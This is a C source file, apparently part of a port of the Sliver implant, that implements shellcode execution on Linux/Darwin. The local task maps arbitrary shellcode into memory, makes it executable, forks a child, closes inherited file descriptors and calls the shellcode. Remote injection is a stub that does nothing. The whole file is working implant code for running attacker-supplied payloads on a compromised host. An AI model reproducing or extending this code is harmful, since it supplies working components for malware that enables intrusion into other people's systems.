/* src/platform/posix/inject.c - TaskReq on POSIX (Go taskrunner task_linux.go equivalent).
 *
 * LocalTask: run the shellcode in a forked child and wait for it. RemoteTask on Linux/Darwin is
 * a no-op in the Go implant (`return nil`) - mirrored here so the command surface matches.
 */
#if defined(_WIN32)
#error "src/platform/posix/inject.c must not be compiled for win32 targets"
#endif

#include "sliver/inject.h"

#include "sliver/log.h"

#include <errno.h>
#include <signal.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <unistd.h>

/* Linux/Darwin RemoteTask returns nil in the Go implant: nothing is injected. */
int sliver_inject_shellcode(uint32_t pid, const unsigned char *data, size_t len, int rwx_pages) {
  (void)pid;
  (void)data;
  (void)len;
  (void)rwx_pages;
  LOG_DEBUG("inject: remote shellcode injection is a no-op on this platform (matches the Go implant)");
  return 0;
}

/* LocalTask: fork a child that runs the shellcode from an RX page, then wait for it.
 * The parent treats a signal or a non-zero exit status as failure (taskrunner.LocalTask). */
int sliver_local_shellcode(const unsigned char *data, size_t len, int rwx_pages) {
  void *mem;
  pid_t pid;
  int status = 0;

  (void)rwx_pages; /* the Go Linux/Darwin LocalTask always maps the page RX in the child */
  if (data == NULL || len == 0) {
    return -1;
  }
  mem = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (mem == MAP_FAILED) {
    LOG_DEBUG("inject: mmap(%u) failed (%d)", (unsigned)len, errno);
    return -1;
  }
  memcpy(mem, data, len);
  if (mprotect(mem, len, PROT_READ | PROT_EXEC) != 0) {
    LOG_DEBUG("inject: mprotect(RX) failed (%d)", errno);
    (void)munmap(mem, len);
    return -1;
  }
  pid = fork();
  if (pid < 0) {
    LOG_DEBUG("inject: fork failed (%d)", errno);
    (void)munmap(mem, len);
    return -1;
  }
  if (pid == 0) {
    /* Child: close inherited descriptors >= 3 like the Go LocalTask, call the shellcode, exit. */
    int fd;
    for (fd = 3; fd < 1024; ++fd) {
      (void)close(fd);
    }
    ((void (*)(void))mem)();
    _exit(0);
  }
  if (waitpid(pid, &status, 0) < 0) {
    LOG_DEBUG("inject: waitpid failed (%d)", errno);
    (void)munmap(mem, len);
    return -1;
  }
  (void)munmap(mem, len);
  if (WIFSIGNALED(status)) {
    LOG_DEBUG("inject: shellcode child killed by signal %d", (int)WTERMSIG(status));
    return -1;
  }
  if (WIFEXITED(status) && WEXITSTATUS(status) != 0) {
    LOG_DEBUG("inject: shellcode child exited %d", (int)WEXITSTATUS(status));
    return -1;
  }
  LOG_DEBUG("inject: local shellcode child finished ok (%u bytes)", (unsigned)len);
  return 0;
}

unsigned long sliver_inject_last_error(void) { return 0; }
const char *sliver_inject_last_step(void) { return "unsupported"; }
